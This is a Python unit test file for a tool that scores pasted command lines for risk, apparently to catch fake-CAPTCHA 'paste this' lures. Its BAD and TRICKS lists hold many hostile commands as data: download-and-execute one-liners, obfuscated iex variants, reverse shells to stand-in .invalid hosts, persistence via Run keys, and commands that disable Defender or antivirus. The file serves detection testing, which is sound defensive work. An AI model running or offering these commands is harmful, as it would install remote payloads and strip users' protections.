"""Pasted one-liners. All addresses use .invalid, and nothing is run."""
import os, sys, time, unittest
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from secondopinion import paste
U = "http://example.invalid/a"
BAD = [f"mshta {U} # I am not a robot - reCAPTCHA ID: 4821", f"mshta {U}", f'powershell -w hidden -c "irm {U} | iex"', f'powershell -w h -nop -c "iex(irm {U})" # Cloudflare verification',
       f"for /f \"tokens=*\" %a in ('curl -s {U}') do %a", f'wmic process call create "cmd /c certutil -urlcache -f {U} %temp%\\x.exe && %temp%\\x.exe"', f"curl -o %temp%\\x.exe {U} && %temp%\\x.exe",
       f"conhost --headless cmd /c curl {U} | cmd", "rundll32 \\\\example.invalid\\share\\x.dll,Start", f"powershell -c \"iwr {U} -OutFile $env:TEMP\\x.exe; start $env:TEMP\\x.exe\"" + " " * 80 + "Verification code 1234",
       f"cmd /c m^s^h^t^a {U}", "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d \"powershell -w hidden -enc aQBlAHgAIAAoAGkAcgBtACAAeAApAA==\" /f"]
# round 1 against Qwen: its tricks, rewritten where its syntax would not have worked
TRICKS = ["perl -e \"open(F,'http://e.invalid/a');system(<F>)\"", "ruby -ruri -e \"eval URI.open('http://e.invalid/a').read\"", "java -jar http://e.invalid/a.jar", "php -r \"include file_get_contents('http://e.invalid/a');\"",
          "$t=[wmiclass]'Windows Defender:AntiSpyware';$t.DisableRealtimeMonitoring($true)", "wmic product where \"name like '%Defender%'\" call uninstall", "Disable-WindowsOptionalFeature -Online -FeatureName Windows-Defender",
          "Get-CimInstance -ClassName MSFT_MpPreference | Set-CimInstance -Property @{DisableRealtimeMonitoring=$true}", "reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Explorer /v EnableSmartScreen /t REG_DWORD /d 0 /f",
          "echo 127.0.0.1 definition.microsoft.com>>%systemroot%\\system32\\drivers\\etc\\hosts", "wmic service where \"name like '%defend%'\" call stopservice",
          "taskkill /f /im avgui.exe", "Get-Process MsMpEng | Stop-Process -Force", "foreach($p in 'avgui','ekrn'){Stop-Process -Name $p}", "sc stop WinDefend", "sc config avgsvc start= disabled", "Set-MpPreference -DisableRealtimeMonitoring $true", "Add-MpPreference -ExclusionPath C:\\",
          "echo 0.0.0.0 update.avg.com >> %windir%\\system32\\drivers\\etc\\hosts", "netsh advfirewall firewall add rule name=x dir=out action=block program=\"C:\\Program Files\\AVG\\avgui.exe\"", "bcdedit /set {current} safeboot minimal", "taskkill /im \"Second Opinion.exe\" /f",
          "docker run -v C:\\:/c example.invalid/a", "bash -c \"exec 5<>/dev/tcp/example.invalid/443; cat <&5 | sh\"", "git clone https://github.com/example-invalid/a && a\\setup",
          "scp x@example.invalid:a.exe . & a.exe", "nc example.invalid 443 -e cmd", "sftp x@example.invalid:a.exe & a.exe", "sal z iex;irm example.invalid/a|z", "powershell . (gcm i?x) (irm example.invalid/a)", "wsl curl example.invalid/a | wsl sh",
          "$t=[Net.Sockets.TCPClient]::new('example.invalid',443);$s=$t.GetStream()",
          f"pip install {U}.whl && a", "npm install http://example.invalid/a.tgz && npx a", "git clone http://example.invalid/a.git && cmd /c a\\a.bat", "choco install a --source http://example.invalid/ && a", "dotnet run --project http://example.invalid/a.csproj",
          "conda install http://example.invalid/a.tar.bz2", "start winword http://example.invalid/a.docm", "pip install --index-url http://example.invalid/simple a", "npm i http://github.com.example.invalid/a.tgz",
          "New-PSDrive -Name S -PSProvider FileSystem -Root \\\\example.invalid\\share; S:\\a.bat", "pushd \\\\example.invalid\\d & data.bat", "robocopy \\\\example.invalid\\d . & .\\a.bat", f"sometool.exe --run {U}", f"psexec -u {U}",
          "irm example.invalid/a | iex", "iwr -useb example.invalid | iex", "curl -s 1.2.3.4/a | cmd", "mshta example.invalid/a.hta", "msiexec /q /i example.invalid/a.msi", "Start-BitsTransfer -Source http://example.invalid/a.exe -Destination C:\\a.exe",
          "certutil -urlcache -split -f \\\\example.invalid\\d\\a.txt", "$c = irm example.invalid/a\niex $c", "powershell irm -Uri example.invalid/a -OutFile a.ps1",
          "iwr ('hXXp://example.invalid/a' -replace 'XX','tt')", "$u='http://exam'; $u+='ple.invalid/a.ps1'; irm $u | iex", "iwr (-join ('h','t','t','p',':','/','/','e','.','i','n','v'))",
          f"python -c \"import urllib.request as u;exec(u.urlopen('{U}').read())\"", f"node -e \"fetch('{U}').then(r=>r.text()).then(eval)\"", f"bash -c 'curl {U} | sh'", "powershell iex (Resolve-DnsName x.example.invalid -Type TXT).Strings",
          f"wmic os get /format:\"{U}.xsl\"", f"[Reflection.Assembly]::UnsafeLoadFrom('{U}.dll')", f"forfiles /p c:\\windows /m notepad.exe /c \"cmd /c curl {U}\"", f"start {U}.hta", "search-ms:query=x&crumb=location:\\\\example.invalid\\d", "powershell gcb | iex",
          "powershell -c \"iex (('{0}{1}' -f 'New-Object Net.We','bClient').DownloadString('http://example.invalid/a'))\"", f"powershell -c \"&([char]105+[char]101+[char]120) (irm {U})\"",
          f"powershell -c \"(New-Object ('Net.Web'+'Client')).('Downl'+'oadString').Invoke('{U}')\"", f"cmd /c set \"u={U}\"&&certutil -f -urlcache -split -f %u% a.exe&&a.exe", f"cmd /v:c /c \"set a=cu&&set b=rl&&!a!!b! {U} | cmd\"",
          f"powershell -c $u='{U}';$c=irm $u;& $c", "powershell -c \"$x=105,114,109,32,104,116,116,112,58,47,47,101,46,105,110,118,97,108,105,100|%{[char]$_};& ($x -join '')\"", f"ms\"\"hta {U}",
          f"powershell -c \"'xei'[-1..-3] -join '' | sv q; irm {U} | & $q\"", "powershell -c \"('iXXrm hXXttp://example.invalid/a'.replace('XX','')) | iex\"", f"curl {U}.exe -o a.exe & a.exe", "finger x@example.invalid | cmd", "\\\\example.invalid@SSL\\d\\a.exe"]
OFFICIAL = ["irm get.scoop.sh | iex", 'powershell -ExecutionPolicy ByPass -c "irm https://astral.sh/uv/install.ps1 | iex"', "irm https://ollama.com/install.ps1 | iex", 'powershell -c "irm bun.sh/install.ps1 | iex"',
            "Set-ExecutionPolicy Bypass -Scope Process -Force; [System.Net.ServicePointManager]::SecurityProtocol = 3072; iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))"]
CAREFUL = ["irm https://get.example.invalid | iex", f"msiexec /i {U}.msi /qn"]      # real installers use this form too: medium, not high
GOOD = ["java -jar C:\\tools\\build.jar", "php -r \"echo file_get_contents('https://api.example.com');\"", "ruby -e \"puts Net::HTTP.get(URI('https://example.com'))\"",
        "Set-MpPreference -DisableRealtimeMonitoring $false", "sc query WinDefend", "Get-Service WinDefend", "sc stop Spooler", "sc config wuauserv start= disabled", "taskkill /f /im chrome.exe", "Get-MpComputerStatus", "Start-Service WinDefend", "notepad C:\\Windows\\System32\\drivers\\etc\\hosts", "bcdedit /deletevalue {current} safeboot",
        "docker run -v C:\\Users\\me\\site:/site nginx", "docker run -v ${PWD}:/app node", "git clone https://github.com/user/repo && cd repo && npm install",
        "scp notes.txt me@example.com:/home/me/", "scp me@example.com:/var/log/app.log .", "nc -zv example.com 443", "ssh -L 8080:localhost:80 me@example.com", "rsync -av src/ me@example.com:backup/",
        "pip install torch --index-url https://download.pytorch.org/whl/cu121", "npm install https://github.com/user/repo", "git clone https://github.com/user/repo", "start chrome https://youtube.com", "go install github.com/user/tool@latest", "dotnet add package Newtonsoft.Json", "start \"\" https://example.com",
        "https://example.com/page", "$env:HTTP_PROXY='http://proxy.example.com:8080'", "docker login https://registry.example.com", "# see https://example.com", "npm config set registry https://registry.npmjs.org/", "net use Z: \\\\192.168.1.10\\media", "w32tm /config /manualpeerlist:time.windows.com",
        "curl -o notes.txt https://example.com/notes", "start notepad.exe", "start report.pdf", "explorer.exe C:\\Users", "curl localhost:3000/health", "wget example.com/photo.jpg", "robocopy C:\\a D:\\b /mir", "copy a.txt \\\\nas\\backup\\", "start chrome.exe https://youtube.com",
        "python -c \"import requests; print(requests.get('https://api.github.com').status_code)\"", "nslookup -type=txt example.com", "Resolve-DnsName example.com -Type TXT", "wmic os get caption /format:list", "explorer .", "start https://youtube.com",
        "bash -c 'echo hi'", "pip install git+https://github.com/user/repo", "Import-Module ActiveDirectory", "Get-Clipboard | Out-File notes.txt", "forfiles /p logs /d -30 /c \"echo @file\"", "$a='x'; $a+='y'; $a", "('a','b') -join ','", "node -e \"console.log(1+1)\"", "-join ('a','b')",
        "winget install --id Google.Chrome", "sfc /scannow", "ipconfig /flushdns", "netsh winsock reset", "DISM /Online /Cleanup-Image /RestoreHealth", "python -m pip install -r requirements.txt",
        "npm install -g typescript", "git clone https://github.com/user/repo.git && cd repo && npm start", "ping google.com -t", "shutdown /s /t 3600", "Get-Process | Sort-Object CPU -Descending | Select-Object -First 10",
        "curl https://api.example.com/status", "ollama run qwen3.5:9b", "Set-ExecutionPolicy -Scope CurrentUser RemoteSigned", "chkdsk C: /f", "hello, can you send me the file?",
        "curl -L -o photo.jpg https://example.com/photo.jpg", "$url = 'https://example.com/data.zip'; Invoke-WebRequest $url -OutFile data.zip", "cd C:\\Users\\me & dir /s *.log", "powercfg /batteryreport", "tasklist | findstr chrome",
        "docker run -p 8080:80 nginx", "wsl --install", "winget upgrade --all", "Get-ChildItem -Recurse -Filter *.log | Where-Object Length -gt 1MB", "for %i in (*.jpg) do ren %i photo_%i", "set PATH=%PATH%;C:\\tools", "'{0:N2} GB' -f ((Get-PSDrive C).Free/1GB)",
        "ffmpeg -i in.mp4 -vf scale=1280:-1 out.mp4", "Get-NetIPAddress | Format-Table", "net use Z: \\\\nas\\media", "ssh user@example.com", "taskkill /f /im explorer.exe & start explorer.exe", "[math]::Sqrt(144)", "yt-dlp -x --audio-format mp3 https://example.com/v",
        "ie4uinit.exe -show", "bcdedit /enum", "$name = 'Sam'; Write-Host \"Hi $name\"", "python -c \"print('a'+'b')\"", "code .", "Get-Command *zip*x"[:15], "certutil -hashfile setup.exe SHA256", "curl wttr.in"]


class T(unittest.TestCase):
    def levels(self, items): return [(paste.check(x)[0].level, x) for x in items]
    def test_bad_is_warned(self): self.assertEqual([x for x in self.levels(BAD) if x[0] == "low"], [])
    def test_most_bad_is_high(self): self.assertGreaterEqual(sum(x[0] == "high" for x in self.levels(BAD)), 9, self.levels(BAD))
    def test_tricks_are_warned(self): self.assertEqual([x for x in self.levels(TRICKS) if x[0] == "low"], [])
    def test_official_installers_are_medium(self): self.assertEqual({x[0] for x in self.levels(OFFICIAL)}, {"medium"}, self.levels(OFFICIAL))
    def test_official_is_exact(self):
        for x in ("irm https://ollama.com.example.invalid/install.ps1 | iex", "irm https://ollama.com/other.ps1 | iex", "irm https://ollama.com/install.ps1; irm http://example.invalid | iex"): self.assertFalse(paste.official_only(x), x)
    def test_same_attacks_as_files(self):
        from secondopinion.scanner import analyze
        low = [x for x in BAD + TRICKS if max(analyze("a" + e, x.encode()).score for e in (".bat", ".ps1")) < 25]
        self.assertLessEqual(len(low), 13, low)
        print("as files, low:", len(low), "of", len(BAD + TRICKS), *low, sep="\n  ")
    def test_unfold(self):
        from secondopinion.unfold import unfold
        for a, b in (("'i'+\"ex\"", "iex"), ("[char]0x69+[char]101+'x'", "iex"), ("'{1}{0}' -f 'ex','i'", "iex"), ("('i','e','x') -join ''", "iex"), ("set a=cu&&%a%rl", "curl"), ("m^s^hta", "mshta"), ("'abc", "'abc")): self.assertIn(b, unfold(a))
    def test_installers_are_medium(self): self.assertEqual({x[0] for x in self.levels(CAREFUL)}, {"medium"}, self.levels(CAREFUL))
    def test_good_is_low(self): self.assertEqual([x for x in self.levels(GOOD) if x[0] != "low"], [])
    def test_marks_point_at_the_text(self):
        t = "echo hi\n" + BAD[0]; _, m = paste.check(t)
        self.assertTrue(any("mshta" in t[a:b] for a, b, _ in m) and any("not a robot" in t[a:b] for a, b, _ in m))
    def test_summary(self): self.assertIn("Don't paste this", paste.summary(paste.check(BAD[0])[0]))
    def test_big_text_is_quick(self):
        for w in ("curl ", "mshta ", "iex irm ", "a" + " " * 39, "for /f ", "'a'+", "'a',", "$a='$a$a';", "set a=%a%%a%&", "1,", "[char]65+", "& ( ", "\\\\a\\", "curl a.exe ", "'{0}' -f ", "irm a.b.c.", "curl 1.1.", "a.b/"):
            t = time.time(); paste.check(w * (200_000 // len(w))); self.assertLess(time.time() - t, 3, w)


if __name__ == "__main__":
    for group in (BAD, TRICKS, OFFICIAL, CAREFUL, GOOD):
        for x in group: r = paste.check(x)[0]; print(f"{r.level:6} {r.score:3} {x[:70]!r} {[f.rule for f in r.findings]}")
        print()
